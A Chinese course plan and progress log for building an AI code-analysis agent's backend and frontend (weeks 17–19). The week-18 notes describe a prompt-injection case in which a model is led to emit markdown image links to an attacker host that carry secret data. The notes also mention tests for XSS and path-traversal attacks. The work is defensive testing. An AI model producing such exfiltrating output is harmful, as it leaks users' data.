任务2：实现用户发送"stop"时中断 Agent 执行
任务3：实现多用户并发（每个用户独立的对话状态）
任务4：对比 SSE 和 WebSocket 在不同场景下的适用性
```

##### 4. 工程化 API 设计与实现

**技术点：**

- 16_API Key 认证：Header 中传递 API Key
- 17_限流（Rate Limiting）：防止滥用
- 18_CORS 配置：允许前端跨域访问
- 19_日志与监控：请求日志、响应时间、错误率
- 20_API 版本管理：/v1/chat、/v2/chat

**练习任务：**

```
任务1：实现 API Key 认证中间件
任务2：实现简单限流：每个 Key 每分钟最多 10 次请求
任务3：配置 CORS 允许前端域名访问
任务4：实现请求日志：记录每次请求的耗时、Token 消耗、用户 ID
```

##### 5. Agent 服务化

**技术点：**

- 21_将 LangGraph Agent 封装为 FastAPI 服务
- 22_会话管理：每个用户维护独立的对话状态
- 23_异步处理：长时间运行的 Agent 任务放入后台
- 24_健康检查接口：/health
- 25_优雅关闭：处理完当前请求再停止服务

**练习任务：**

```
任务1：将你第 13 周的 LangGraph Agent 完整封装为 API 服务
任务2：实现会话管理：用 session_id 区分不同用户的对话
任务3：实现 /health 健康检查接口
任务4：用 Docker 打包你的 API 服务
```

#### 北极星对齐（D2 补充，开课时再细化）

本周的服务化练习都以北极星产品为对象：**产品后端 + Agent Runtime 接入**。

- 仓库导入与索引任务 API（异步任务，可查询进度）
- 知识问答与影响分析 API（SSE 流式返回执行过程和结论）
- 任务与 Session 管理，接入第 15 周的 Agent Runtime（状态、权限、预算）

**追加验收：**

- [x]  能通过 API 提交一个仓库并完成索引（17b：本机 src/framework、GitHub starlette 1.10.0）
- [x]  影响分析请求能以 SSE 流式返回执行过程和最终报告（17c）

#### 开课复审（2026-12-14）

装了 `fastapi==0.168.0`、`uvicorn==0.56.0`（pipenv 固定版本；uvicorn、starlette 1.10、sse-starlette 原本就被 mcp 带进来了）。重新 lock 时顺带升了 4 个没固定版本的间接依赖（flatbuffers、jsonpatch、pybase64、sse-starlette 3.7.1 → 3.8.0）。
对照**装好的源码**核实，不凭印象：

- **FastAPI 现在原生支持 SSE**：`fastapi.sse.EventSourceResponse` + `ServerSentEvent`（带 `id` / `event` / `retry`），在路径函数里 `yield` 就行；空闲 15 秒自动发 `: ping` 注释当心跳。不用再自己拼 `data: ...\n\n`，也不需要 sse-starlette
- **FastAPI 内置了 OpenTelemetry 埋点**（`FastAPI(telemetry={...})`）：用全局 tracer provider，默认不自动加导出器（`FASTAPI_OTEL_AUTO_CONFIGURE` 不设就不往外发），可以直接接第 14 周的 `framework/otel.py` → 本机 Phoenix
- 旧教程的 `@app.on_event("startup")` 已不推荐，用 `lifespan`；依赖注入用 `Annotated[..., Depends(...)]`

**这周最大的变化：服务对象从"一个 /chat 接口"换成北极星产品的后端**。第 16 周定下的 product v2_prompt（第 13 周的 ReAct 图 + 第 12 周的代码库工具）和第 15 周的 `AgentRuntime`（任务状态机、事件日志、恢复、取消、预算）都已经有了，本周要做的是把它们接到 HTTP 上，并解决"接到 HTTP 上才出现"的问题：

- **执行和连接分开**：Agent 一次运行要几十秒到几分钟，不能绑在一个 HTTP 请求上。任务交给后台 worker 跑，事件写进 TaskStore 的事件日志；SSE 接口只是"读事件日志并推送"。浏览器断开不会杀掉任务，重连时带 `Last-Event-ID`（上次收到的事件编号）从断点续读。这是第 15 周事件日志在服务层的直接用途
- **同步代码别堵住事件循环（event loop）**：LangGraph 图和 `AgentRuntime.run` 都是同步的。写在 `async def` 路由里直接调用，会让整个服务在这段时间里不响应任何请求（包括 /health）。要实测 `def` 路由 / `async def` 直接调用 / 放进线程池三种写法
- **分层（小记《从零设计 Agent 后端》的领域层 / 应用层 / 适配层 + 组装根）**：HTTP 只是一个适配器，业务服务不知道 FastAPI 的存在；模型、存储都通过接口注入，测试时用第 12 周的 `ScriptedModel`（按脚本返回 tool call 的假模型）替换，**接口行为的测试不花 token**
- **代码库工具要能换仓库**：第 12 周的 `codebase_tools` 写死了 httpx。北极星要求"提交一个仓库并完成索引"，所以把工具改成绑定在一个 `RepoIndex`（某个仓库的调用图 + 文档索引）上，并用第二个仓库验证（本项目自己的 `src/framework`，不用下载，答案可以用 AST 算出来）
- **AI 服务特有的限流**：除了"每分钟几次请求"，还要按 token 限额（一次 Agent 运行可能用掉几万 token，请求数相同、成本差几十倍）
- **多用户的越权访问**：用户 A 用自己的 key 读用户 B 的任务（BOLA：Broken Object Level Authorization，对象级越权，API 安全排名第一的问题），要有测试

**任务拆分（17a-17g）：**

| 任务 | 内容 | 用到的前面成果 |
|------|------|----------------|
| 17a | FastAPI 基础 + 分层：同步问答接口、Pydantic 请求 / 响应、错误映射（业务失败 / 模型限流 / 参数错误各返回什么状态码）、依赖注入和 `dependency_overrides`、事件循环阻塞实验 | product v2_prompt、ScriptedModel |
| 17b | 仓库导入与索引任务：`RepoIndex` 重构、`POST /v1/repos`（只允许白名单目录或固定版本的 git 仓库，防路径穿越）、后台索引带进度、第二个仓库的影响分析正确性 | 第 10 周调用图、第 16 周 impact 题生成 |
| 17c | 任务 + SSE：提交影响分析任务、事件流（工具调用、模型输出 token、最终报告）、断线重连不丢不重、中途出错怎么推送 | 第 15 周 TaskStore / AgentRuntime |
| 17d | WebSocket：同一连接上取消任务、审批有副作用的工具（第 13 周 `interrupt()`）、心跳；和"SSE + REST 命令"对比，决定产品用哪种 | 第 13 周 13c 审批、第 15 周取消 |
| 17e | 工程化：API Key（只存哈希）、按请求数 + token 的限流、CORS 白名单、越权测试、请求体大小限制、请求 ID + 结构化日志 + OTel；攻击测试表（同 15c 的写法） | 第 14 周 OTel / Phoenix |
| 17f | 服务化收尾：lifespan（启动时恢复中断的任务、关闭时排空）、/health 与 /ready、并发上限与排队、用假模型压测（p50 / p95、事件循环延迟）、Docker 打包（非 root、`.env.dev` 不进镜像）、容器里 kill 后重启续跑 | 第 15 周恢复、15c Docker |
| 17g | 同一个后端再暴露 MCP 接口（同一份业务函数，REST 给自己的前端，MCP 给 Claude Code / Kiro 这类现成 Agent），共用鉴权 | 第 12 周 MCP Server、第 13 周"自建 vs 用现成 Agent"的结论 |

**进展记录：**
- 17a（2026-12-14）：按计划完成。`async def` 里直接调同步 Agent 时 /health 等 8 秒，`def` 路由 8 ms
- 17b（2026-12-14）：第二、三个仓库是本项目的 `src/framework`（本机）和 starlette 1.10.0（GitHub）；攻击表 19/19。偏离计划的发现：第 16 周上线的 v2_prompt 到 starlette 的 2 跳题只对 2/8，v2（get_impact 直接返回定义位置）8/8，**产品默认版本改成 v2**。交叉验证用方舟 doubao-seed-2.0-mini（额度只够 starlette 4 道题）
- 17c（2026-12-14）：按计划完成。计划外的两个发现：token 流式让第 15 周运行时的取消判断出错（已修）；SQLite 默认日志模式下每个 token 一次提交，10 个并发任务慢 3.3 倍，服务改用 WAL
- 17d（2026-12-14）：按计划完成，结论是**产品用 SSE + REST 命令**，WebSocket 只做对照。审批用的有副作用工具是假的"发评论"（只写 SQLite）
- 17e（2026-12-14）：按计划完成。补充了计划里没写的两项：浏览器流式接口用的短期 stream token（EventSource 不能带请求头）、普通用户不能导入本机目录（角色）
- 17f（2026-12-15）：按计划完成。部署环境才暴露的两个问题：访问日志没有 handler（uvicorn 下不输出）、容器里进程号重复让第 15 周的孤儿任务检测失效（已修）

**模型和额度：** 接口机制（路由、SSE、重连、取消、鉴权、压测）全部用 ScriptedModel，不花 token；只有 17b 的第二个仓库正确性、17c / 17f 的端到端演示用真实模型（SCNet-Max 为主，17b 用方舟 glm-5.3-flash 或 doubao-seed-2.0-mini 交叉验证）。

**外部材料（只当线索）：** 小记《从零设计 Agent 后端》→ 17a 分层；《SSE vs WebSocket》→ 17c / 17d（它说"HTTP/1.1 下同一域名最多 6 个 SSE 连接"，要实测浏览器行为留到第 18 周）；《MCP 架构与选型》→ 17g（远程用 Streamable HTTP + OAuth；本周只做 API Key，OAuth 2.1 只记概念）；《Wiki vs RAG》→ 17b 索引时顺带生成一份确定性的仓库地图（模块树 + 主要符号），给第 18 周的前端当导航，LLM 生成 Wiki 留到第 19 周再评估。

**明确不做：** Celery / Redis 任务队列（单机 SQLite + 线程 worker 够用；多实例部署才需要，在 notes 里写清楚什么时候该换）、OAuth / 用户注册登录、公网部署（第 19 周）、K8s。

#### 本周验收标准

- [x]  FastAPI 服务运行正常，支持 REST + SSE + WebSocket
- [x]  LangGraph Agent 完整封装为 API
- [x]  实现了认证、限流、CORS、日志
- [x]  服务可以用 Docker 打包部署
- [x]  API 文档（Swagger）完整可用

**实际完成情况（2026-12-15）：** 7 个任务文件 17a-17g，结果见 `src/week17_backend/docs/notes.md`（§8 是周总结）。服务代码在 `src/week17_backend/service/`（core / api / main / repos / tasks / actions / security / mcp_surface），部署文件在 `deploy/`。
- 产品默认版本从 v2_prompt 改成 v2（17b：换仓库后 prompt 规则失效、工具修复有效）；产品通信用 SSE + REST 命令（17d）
- 第 15 周 `framework/harness.py` 新增：事件 id 读取、token 事件、WAL、awaiting_input 与 resume、should_stop；修了三个只在服务形态下出现的问题（token 流式下取消被判成 succeeded、interrupt 更新的格式、容器里进程号重复导致不恢复）
- MCP 接口（17g）：同一批工具给外部 Agent，通用 prompt 下 starlette 影响分析 8/8

---

### 第 18 周：前端 UX 与状态管理

> **本周内容：**
> 1. [聊天界面基础](#1-聊天界面基础)  
> 2. [流式渲染](#2-流式渲染)  
> 3. [交互控制](#3-交互控制)  
> 4. [富文本渲染](#4-富文本渲染)  
> 5. [多模态交互](#5-多模态交互)  



**课时：5天 | 技术点：25项 | 学习方式：动手实操**

#### 学习目标

- 01_用 React/Next.js 构建 AI 聊天界面
- 02_实现流式渲染（打字机效果）
- 03_实现对话状态管理（多轮、分支、重试）
- 04_实现用户中断（Stop Generating）
- 05_实现 Markdown 渲染与代码高亮

#### 主讲内容

##### 1. 聊天界面基础

**技术点：**

- 01_Next.js 项目搭建（App Router）
- 02_聊天 UI 组件：消息列表、输入框、发送按钮
- 03_消息数据结构：{role, content, timestamp, status}
- 04_自动滚动到底部
- 05_响应式布局（PC + 移动端）

**练习任务：**

```
任务1：用 Next.js 创建项目，搭建基本聊天 UI
任务2：实现消息列表的渲染（区分用户消息和 AI 消息的样式）
任务3：实现输入框 + 发送按钮 + Enter 快捷键
任务4：实现自动滚动到最新消息
```

##### 2. 流式渲染

**技术点：**

- 06_fetch + ReadableStream 消费 SSE
- 07_逐字渲染：每收到一个 chunk 就追加到当前消息
- 08_打字机光标效果
- 09_流式过程中的 Loading 状态管理
- 10_流式错误处理：连接中断时的 UI 反馈

**练习任务：**

```
任务1：用 fetch 连接后端 SSE 接口，实现逐字渲染
任务2：添加打字机光标动画
任务3：实现 Loading 状态：发送后显示"AI 正在思考..."
任务4：实现错误处理：网络断开时显示重试按钮
```

##### 3. 交互控制

**技术点：**

- 11_Stop Generating：用户点击停止按钮中断生成
- 12_AbortController：前端取消 fetch 请求
- 13_Regenerate：重新生成上一条回答
- 14_Edit & Resend：编辑之前的消息重新发送
- 15_对话分支：从某条消息开始分叉

**练习任务：**

```
任务1：实现 Stop 按钮，点击后中断流式接收
任务2：实现 Regenerate 按钮，重新生成最后一条 AI 回复
任务3：实现消息编辑：点击用户消息可以修改并重新发送
任务4：实现对话历史的本地存储（localStorage）
```

##### 4. 富文本渲染

**技术点：**

- 16_Markdown 渲染：react-markdown 库
- 17_代码块高亮：highlight.js 或 Prism
- 18_代码块复制按钮
- 19_表格、列表、链接的正确渲染
- 20_LaTeX 数学公式渲染（如果需要）

**练习任务：**

```
任务1：集成 react-markdown，渲染 AI 回复中的 Markdown
任务2：实现代码块语法高亮 + 复制按钮
任务3：测试各种 Markdown 元素的渲染效果
任务4：实现流式 Markdown 渲染（边接收边渲染，不闪烁）
```

##### 5. 多模态交互

**技术点：**

- 21_文件上传：拖拽或点击上传文档/图片
- 22_图片预览：上传的图片在对话中显示
- 23_语音输入：浏览器 Web Speech API 或录音上传
- 24_来源引用：AI 回答中的引用可以点击查看原文
- 25_反馈机制：👍👎 按钮收集用户反馈

**练习任务：**

```
任务1：实现文件上传功能（支持 PDF、图片）
任务2：上传图片后调用 Vision API，在对话中显示分析结果
任务3：实现 👍👎 反馈按钮，将反馈发送到后端记录
任务4：实现来源引用：点击 [1] 可以展开查看原文片段
```

#### 北极星对齐（D2 补充，开课时再细化）

本周前端在聊天界面之外，重点做产品特有的交互：

- 影响分析报告视图：每条结论 + 证据 + 可信程度（有直接证据 / 需要验证 / 建议）
- 证据可点击，跳转到对应代码片段或文档原文
- Agent 执行过程展示，以及高风险动作的人工审批交互

**追加验收：**

- [x]  报告视图能展示每条结论的证据和可信程度
- [x]  能在 UI 中查看执行过程，并完成一次人工审批

#### 开课复审（2026-12-15）

**前提变了：后端不是"聊天接口"，是第 17 周的任务服务。** 一个问题 = 一个后台任务（202 + SSE 事件流 + `/cancel` + `/decision`），事件有
status / model_start / tool_start / step / token / failure / end 等多种，不是一串文字。所以原大纲里按"聊天 + 打字机"设计的练习要改成
"任务界面"：消息列表变成任务时间线，Stop 不只是断开连接，Regenerate / Edit 是提交新任务。

**环境（开课前核实）：**
- Node 22.22.2；默认 npm 源（proj-eds-npm-local）里没有 react / next。公司 Artifactory 的 `npm-remote` 是 npmjs 的代理，版本和公网一致，
  **前端依赖都从它装**（`--registry .../api/npm/npm-remote/`，写进 `apps/web/.npmrc`，不改全局配置），固定版本
- 可用版本：next 16.5.1、react 19.3.1、TypeScript 7.0.2、tailwindcss 4.3.5、react-markdown 10.1.0、streamdown 2.8.3、shiki 4.6.1、
  vitest 5.1.2、@playwright/test 1.66.0、@axe-core/playwright 4.14.1、openapi-typescript 7.13.0、ai（Vercel AI SDK）7.1.5
- 本机缓存了 Playwright 的 chromium-1223；装好后核对它对应哪个 Playwright 版本，对不上时用 executablePath 指过去，不从外网下载浏览器

**对技术点的调整（2025-2026 实践）：**
- **API key 不进浏览器**：用 BFF（Backend for Frontend：Next.js 服务端持有 key，浏览器只和同源的 Next 通信）。第 17 周的 stream-token
  （浏览器直连后端时给 EventSource 用）作为对照方案实测一次，比较两者的连接数、重连、安全边界
- **事件流用 reducer 管状态**：任务状态机（pending → running → awaiting_input → succeeded / failed / cancelled）放在一个纯函数 reducer 里，
  可以脱离浏览器单测；token 太密时按帧合并（requestAnimationFrame），量一下逐 token 渲染和合并渲染的差别
- **断线重连**：Last-Event-ID 续传（第 17 周后端已支持）；浏览器 HTTP/1.1 每个域名最多 6 个连接（INDEX 63 号小记留下的待测项）在 Playwright 里实测
- **Stop ≠ 断开**：AbortController 只关掉浏览器这一端，后端任务照样跑、照样花 token；Stop 要调 `/cancel`，再等事件流里的状态确认
- **流式 Markdown**：没闭合的代码块、表格在流式过程中会闪烁和跳动；对比 react-markdown 直接渲染和 streamdown（专为流式设计，
  会补全没闭合的 Markdown）
- **渲染模型输出的安全**（承接第 15 周护栏、第 16 周注入评估）：Markdown 里的原始 HTML、`javascript:` 链接，以及**图片外带数据**
  （注入让模型输出 `![](https://攻击者/?q=机密)`，浏览器一渲染就把数据发出去）都要实测；外部图片默认不加载
- **Generative UI**（OpenUI 小记）：本产品不让模型生成 UI 描述；后端把回答解析成结构化数据（第 17 周的 EvidenceRow），
  前端只渲染已知组件（报告表、证据卡、审批卡）——模型输出只是数据，不决定界面
- **类型契约**：用 openapi-typescript 从 FastAPI 的 OpenAPI 生成 TS 类型，后端改了字段，前端编译就报错
- **无障碍（accessibility）**：流式区域用 aria-live、键盘能完成全部操作，用 axe 自动检查
- **测试**：reducer / 组件用 Vitest，端到端用 Playwright 连**真的 uvicorn 子进程**（第 17 周的规则：在真实部署形态里测）；大部分用假模型，
  最后用 SCNet-Max 跑一次真实任务
- **不采用 Vercel AI SDK 的 useChat**：它的协议是"聊天消息 + 部件"，本产品的审批、取消、断点续传都在自己的任务事件里，
  套进去要写一层转换且丢掉这些语义。在笔记里对照它的消息部件（text / reasoning / tool / data）和本产品事件的对应关系
- **多模态**：本产品是代码库助手，§5 改成"上传 diff / patch 文件做变更影响分析"（文件上传、拖拽、大小和类型校验在前后端各做一次）。
  图片和语音输入和产品关系不大，记进 `cross_week_deferrals.md`（语音还涉及 Chrome 的 Web Speech API 会把音频发到外部服务）
- **反馈 👍👎**：存到后端，👎 的任务可以导出成第 14e / 16 周格式的回归用例，把用户反馈接回评估集

**任务文件的形式**：前端代码在 `apps/web/`（Next.js 项目，不能一个任务一个文件），所以每个任务一个说明文件
`src/week18_frontend/18x_*.md`（中文任务说明 + 检查题），实验驱动脚本仍是 `18x_*.py`，结果写进 notes。

**任务拆分：**

| 任务 | 内容 |
|---|---|
| 18-0 | 产品代码抽取：从各周目录**复制**到 `apps/codebase-intel/`（包 `codebase_intel`：domain / agent / runtime / api），只保留产品用到的代码；第 17 周的检查改成 pytest，第 16 周的评估门槛分数不变；补前端要的接口（任务列表、源码片段、反馈、diff 提交） |
| 18a | Next.js 骨架 + BFF + 类型契约：仓库列表、提交任务、key 不出服务端（检查打包产物和网络请求里没有 key） |
| 18b | 事件流渲染：reducer 状态机、fetch 流 vs EventSource、按帧合并、Last-Event-ID 重连、6 连接上限、aria-live |
| 18c | 交互控制：Stop（cancel 与断开的区别）、Regenerate / Edit（新任务 + parent）、任务历史以服务端为准 |
| 18d | 富文本与安全渲染：Markdown、代码高亮、复制、流式不闪烁；XSS 和图片外带攻击表；证据 `file:line` 点开看源码 |
| 18e | 北极星报告视图：结论 / 证据 / 可信程度、执行过程时间线、审批卡（批准 / 改参数 / 拒绝、重复点击） |
| 18f | diff 上传做影响分析 + 👍👎 反馈接回回归用例 |
| 18g | 端到端：Playwright 连真实服务、axe 无障碍检查、生产构建、SCNet-Max 真实任务验收；周总结 |

**进展（随任务更新）：**
- 18-0（2026-12-15）：`apps/codebase-intel/`（domain / agent / runtime / api + evals + tests + deploy）。和学习仓库逐字对比：prompt 与工具 schema 9/9、
  工具返回 46/46、评分器 1828/1828、门槛数字 6/6；第 17 周的检查改成 45 个 pytest（不调用模型）；`testing.py` 是假模型版的整个服务，前端开发用它。
  发现第 17 周的依赖清单漏了 `mcp`。镜像 465 MB。见 week18 notes §1
- 18a（2026-12-15）：`apps/web/`（Next.js 16.5.1，TS 5.9.3：openapi-typescript 不支持 TS 7）。BFF 白名单 7/7 拦住、SSE 边收边转发；key 不在构建产物、HTML、浏览器 JS 里，
  对照组：客户端 import 服务端模块构建失败、`NEXT_PUBLIC_` 前缀把值写进浏览器 JS；后端改字段名前端 typecheck 报 2 处。见 week18 notes §2
- 18b（2026-12-15）：事件类型 + SSE 解析器 + reducer + hook，vitest 9 个。真浏览器实测：按帧合并渲染次数少 15-19 倍（纯文本时都不卡）；
  后端 kill -9 重启，fetch 流接上，EventSource 经 BFF（重连撞上 502）和直连（token 签名密钥变了 / 60 秒过期）都永久断开；6 个 SSE 后同源第 7 个页面加载不出来。
  修了后端 `tool_start.args` 是 Python repr 的问题。见 week18 notes §3
- 18c（2026-12-15）：后端 `GET /v1/tasks` + `parent_id`；停止 / 重新生成 / 编辑 / 版本链接 / 服务端历史。关页面后任务照样跑完；**最后一次模型调用流式作答时按停止原来没用**
  （运行时只在两步之间看标记，break 出 stream 循环 LangGraph 仍把节点做完），改成在 token 回调里抛异常，停止后 0.2-1.4 秒结束。见 week18 notes §4
- 18d（2026-12-15）：react-markdown + 自己的安全配置 + 证据链接到源码页（后端 `/source`，9 种路径攻击 404）。12 种渲染攻击：两个库的**默认配置都会加载图片**，
  把数据发给攻击者（2 / 3 次），本项目配置 0 次；streamdown 流式观感只好一点（露出原始符号 0 vs 2/438 次采样），长任务时长约 1.7 倍。见 week18 notes §5
- 18e（2026-12-15）：证据报告（服务端核对每条证据的位置：定义行 / 普通行 / 文档 / 不存在，"标为确认但核对不上"高亮）+ 审批卡。
  发现同一帧连点两次批准会发两次请求（state 防重复不够，后端 409 兜住了），提问和重新生成同样的写法会建两个任务，都改成 ref。见 week18 notes §6
- 18f（2026-12-15）：diff 上传（服务端按旧行号确定性地找出改动的方法，再提交影响分析）、前后端两遍校验；👍👎 反馈 + admin 导出回归用例候选（expected 留空要人补）。
  发现 BFF 共用一个 key，几十秒内就撞上后端按 key 的限流，任务页整页报错；页面改成可降级，按用户限流留第 19 周。见 week18 notes §7
- 18g（2026-12-15）：`e2e/product.spec.ts` 7 个流程 + axe 4 个状态 0 违规；真实模型经 UI：SCNet-Max 和 glm-5.3-flash 都走通提问（imp11 评分器判对）/ diff / 审批三条流程。周总结 week18 notes §9；
  语雀已发布周笔记和理论文档《问: AI Agent 的前端和普通 Web 前端有什么不一样?》

**实际完成情况（2026-12-15）：** 8 个任务（18-0、18a-18g），结果见 `src/week18_frontend/docs/notes.md`。和复审块的出入：§5 多模态改成 diff 上传（D4）；
多出来的后端改动（任务列表、parent_id、源码接口、证据核对、diff、反馈、流式中途取消）都在 `apps/codebase-intel`；BFF 共用 key 的限流问题和 CSP 留到第 19 周。

#### 本周验收标准

- [x]  完整的聊天 UI，支持流式渲染（任务界面：时间线 + 流式回答 + 证据报告）
- [x]  实现了 Stop、Regenerate、Edit 等交互控制
- [x]  Markdown + 代码高亮渲染正常
- [x]  支持文件/图片上传（改为 diff / patch 文件上传，图片见 D4）
- [x]  前后端联调通过，完整对话流程跑通（Playwright 回归 7 个流程 + 真实模型 2 个）

---

### 第 19 周：产品集成与作品集打磨

> **本周内容：**
> 1. [系统整合](#1-系统整合)  
> 2. [性能优化](#2-性能优化)  
> 3. [部署方案](#3-部署方案)  
> 4. [文档与展示准备](#4-文档与展示准备)  



**课时：5天 | 技术点：20项 | 学习方式：项目实战**

#### 学习目标

- 01_将前 18 周的所有组件整合为一个完整产品
- 02_进行端到端测试与性能优化
- 03_实现可复现的部署方案（Docker 一键启动；云部署可选）
- 04_编写用户文档和技术文档
- 05_准备作品展示

#### 主讲内容

##### 1. 系统整合

**技术点：**

- 01_前后端联调：解决跨域、认证、数据格式等问题
- 02_环境配置管理：开发/测试/生产环境的配置分离
- 03_数据库选择：对话历史存 PostgreSQL、向量存 ChromaDB/Milvus
- 04_文件存储：上传的文档存储方案
- 05_完整的系统架构图

**练习任务：**

```
任务1：画出完整的系统架构图（前端、后端、向量库、LLM API、MCP Server）
任务2：解决所有联调问题，确保端到端流程顺畅
任务3：实现环境配置分离（.env.development、.env.production）
任务4：编写 docker-compose.yml 一键启动所有服务
```

##### 2. 性能优化

**技术点：**

- 06_首字延迟优化：减少 TTFT（Time To First Token）
- 07_并发处理：多用户同时使用时的性能
- 08_缓存策略：常见问题的答案缓存
- 09_向量库索引优化：大数据量下的检索速度
- 10_前端性能：虚拟列表、懒加载

**练习任务：**

```
任务1：用 locust 或 ab 做基本性能测试，记录 TTFT 和并发下的延迟
任务2：（可选增强）实现 Redis 缓存层，缓存热门问题的答案
任务3：优化前端：消息列表超过 100 条时使用虚拟滚动
任务4：记录优化前后的性能指标对比
```

##### 3. 部署方案

**技术点：**

- 11_Docker 容器化：前端、后端、数据库分别打包
- 12_docker-compose：本地一键部署
- 13_云部署选项：Vercel（前端）+ Railway/Fly.io（后端）
- 14_域名与 HTTPS 配置
- 15_CI/CD：代码推送后自动部署

**练习任务：**

```
任务1：编写 Dockerfile（前端和后端各一个）
任务2：编写 docker-compose.yml 整合所有服务
任务3：（可选增强）部署到云平台，获得一个公网可访问的 URL
任务4：（可选增强）配置 GitHub Actions 实现自动部署
```

##### 4. 文档与展示准备

**技术点：**

- 16_README.md：项目介绍、技术栈、快速启动
- 17_API 文档：接口说明（FastAPI 自动生成）
- 18_架构文档：系统设计决策与权衡
- 19_Demo 视频：录制 2-3 分钟的产品演示
- 20_GitHub 仓库整理：清理代码、添加 .gitignore、LICENSE

**练习任务：**

```
任务1：编写完整的 README.md（项目介绍、截图、技术栈、部署方式）
任务2：编写架构文档：为什么选择这些技术、做了哪些权衡
任务3：录制 Demo 视频展示核心功能
任务4：整理 GitHub 仓库，确保代码整洁、文档完整
```

#### 北极星对齐（D2 补充，开课时再细化）

本周的验收以**产品能力闭环**为核心，分"核心必做"和"可选增强"两档（作品集优先，不按收费产品要求）。

**核心必做 · 产品能力：**

- [x]  用户能导入真实仓库，并提出知识问答或变更影响分析任务（17b starlette、19c compose 里的真实任务、18f diff）
- [x]  回答和影响分析都带代码/文档证据，证据不足时明确标注"需要验证"（18e 服务端核对证据位置；动态调用题 test 93%）
- [x]  执行过程可追踪，失败时能定位到具体步骤（事件日志 + 时间线 + 19e OTel，故障注入时失败的那次调用是红的）
- [x]  第 16 周的产品级评估集有当前版本的分数（19e：v2 test pass@1 98% [95%, 100%]，pass^3 95%）

#### 开课复审（2026-12-15）

**前提变了：** 原大纲按"把各周组件拼成一个产品"来写，但产品在第 17-18 周已经拼好了：后端 `apps/codebase-intel`（任务服务、SSE、审批、鉴权、MCP、Docker），
前端 `apps/web`（BFF、事件流、证据报告、diff 上传、反馈），76 个 pytest + 7 个 Playwright 流程。所以 §1 的"联调、架构图"不用从头做，
本周补的是**上线形态缺的东西**和**作品集**：

- 第 18 周留下的：BFF 共用一个 key（所有用户共用一个限流桶）、没有 CSP、前端没有镜像、两个服务没法一条命令起来
- 第 16 周验收项"当前版本有分数"：上线版本在第 17 周改成了 v2，**v2 只在 dev 上有分数，test 还没跑**
- "执行过程可追踪"：产品里有任务事件日志和 UI 时间线；OTel 只有 HTTP 层（FastAPI 的 `telemetry` 参数，默认不导出），没有第 14 周那样的模型 / 工具 span

**对技术点的调整（2025-2026 实践）：**
- **登录与身份（§1 认证）**：浏览器只拿 httpOnly + SameSite 的会话 cookie，后端按用户记账和限流。两种做法实测前先对比：
  ① BFF 持有一个服务 key，转发时带上用户身份（后端要信任 BFF，BFF 被攻破等于所有用户被攻破）；
  ② 登录后后端签发**每个用户自己的**短期会话 token，BFF 只把它放进 cookie（后端不需要信任 BFF）。倾向 ②。
  Auth.js / Better Auth 这类库在没有外部身份提供方（OAuth / OIDC）时只剩用户名密码，作品集用不着，先读文档确认再定。
  要测：密码哈希（不存明文）、会话过期与登出、CSRF（跨站请求伪造：SameSite + 改动类请求检查 Origin）、登录接口限流、越权表沿用第 17 周
- **CSP 与安全响应头**：Next 16 把 middleware 改名为 proxy（已在装好的 next 里核实常量 `PROXY_FILENAME = 'proxy'`），用它给每个请求生成 nonce。
  用第 18d 的攻击表复测一次：**把 react-markdown 换回默认配置**，看 CSP 能不能单独挡住图片外带——这是纵深防御（defense in depth：一层失守还有下一层）的实测
- **部署（§3）**：前端用 Next 的 standalone 输出单独打镜像；docker-compose 起后端 + 前端，健康检查、重启策略、数据卷、只读根文件系统沿用 17f。
  dev / prod 配置分离用环境变量和 compose 文件，不建 `.env.production` 这种会被误提交的文件。要在 compose 里重做 kill -9 和重启测试。
  **前端镜像要拉 `node:22-slim`，需要用户同意**（和第 15 周拉 python 镜像一样）
- **数据库（§1 原技术点 03）**：不换 PostgreSQL。单机部署、SQLite + WAL 在第 17 周量过够用；把"什么时候该换"写进架构文档（多副本、多进程写同一个库时）
- **性能（§2）**：先量再优化（第 10 周的规则）。用真实模型量每类任务的首个事件、首个 token、总时长、token 和成本（P50 / P95）；
  并发用假模型经 BFF 压一次。**虚拟滚动和 Redis 答案缓存只在量出问题时才做**：一个任务的时间线通常几十个事件；第 14d 量过，LLM 精确缓存在 Agent 里只命中第一次调用
- **可观测性**：产品接上第 14 周的 OTel，compose 里可选起 Phoenix（`profile`，默认不起）；验收"失败时能定位到具体步骤"用一次故障注入来证明
- **CI（原可选，改为核心）**：GitHub Actions 只跑不花钱的检查：ruff、pytest（假模型）、评估门槛（只读缓存）、前端 typecheck / 单测 / 生产构建 / Playwright（假模型）、
  镜像构建、lockfile 检查。**真实模型评估不进 CI**（没有 key、花钱）。小记 945920（AI 代码验收）的"测试要展示命令和结果"就是 CI 做的事
- **作品集文档（§4）**：产品 README（截图用 Playwright 截）、架构文档用 ADR（Architecture Decision Record，架构决策记录）的形式，
  每条决策附本项目的实验数据（Single Agent、v2 工具、SSE + REST、BFF、SQLite）；API 文档用已有的 openapi.json
- **Demo 视频**：用 Playwright 的录屏把一次真实模型的完整流程录下来（导入 → 提问 → 证据报告 → diff 影响分析 → 审批），脚本化、可重录
- **独立仓库**：`git subtree split --prefix=apps` 会把 apps/ 的历史一起带走，其中 `84407bf` 的 package-lock.json 有公司内网地址。
  新仓库建议**从一次全新的提交开始**（不改写学习仓库的历史）。建 GitHub 仓库、选 LICENSE 要用户决定

**不做 / 留作可选：**
- Redis、PostgreSQL、Milvus、云部署、域名 HTTPS：作品集用本地 compose 能复现即可；在架构文档里写清楚换的条件
- 生成 Patch → 隔离环境跑测试 → 审批后生成 PR：第 13g（coder + reviewer）和第 15c（Docker 沙箱）都有了，有余力再接进产品
- 报错截图转成问题（D4）：评估后不做，理由记进 D4
- LLM Wiki（小记 94227011、94222691）：第 17b 已有确定性的仓库地图；预先让模型整理主题文档要先量出"现在的检索哪里不够"，本周不做

**额度：** SCNet-Max 约 6238 万（主力）。方舟强模型只剩 glm-5.4 约 9.6 万、deepseek-v4-pro GA 约 10.6 万、kimi 约 5.2 万，
够 v2 在 test 上做一次小规模交叉验证，不够全量。`doubao-seed-2-0-code`、`doubao-seed-2-0-pro`、`deepseek-v4-pro`（预览版）的 50 万额度对应的模型都已下线（Shutdown）。
2026-12-15 新增百炼 `deepseek-v4.1-flash-1214` 100 万（探测各项正常），交叉验证的主力改用它（中档、和 SCNet 不同系列），方舟强模型留给关键结论。

**任务拆分：**

| 任务 | 内容 |
|---|---|
| 19a | 登录与按用户的身份：会话 cookie、密码哈希、过期与登出、CSRF、登录限流；修掉 BFF 共用 key 的限流问题；越权表 |
| 19b | CSP 与安全响应头：nonce、`img-src 'self'`；用默认 react-markdown 复测 18d 攻击表 |
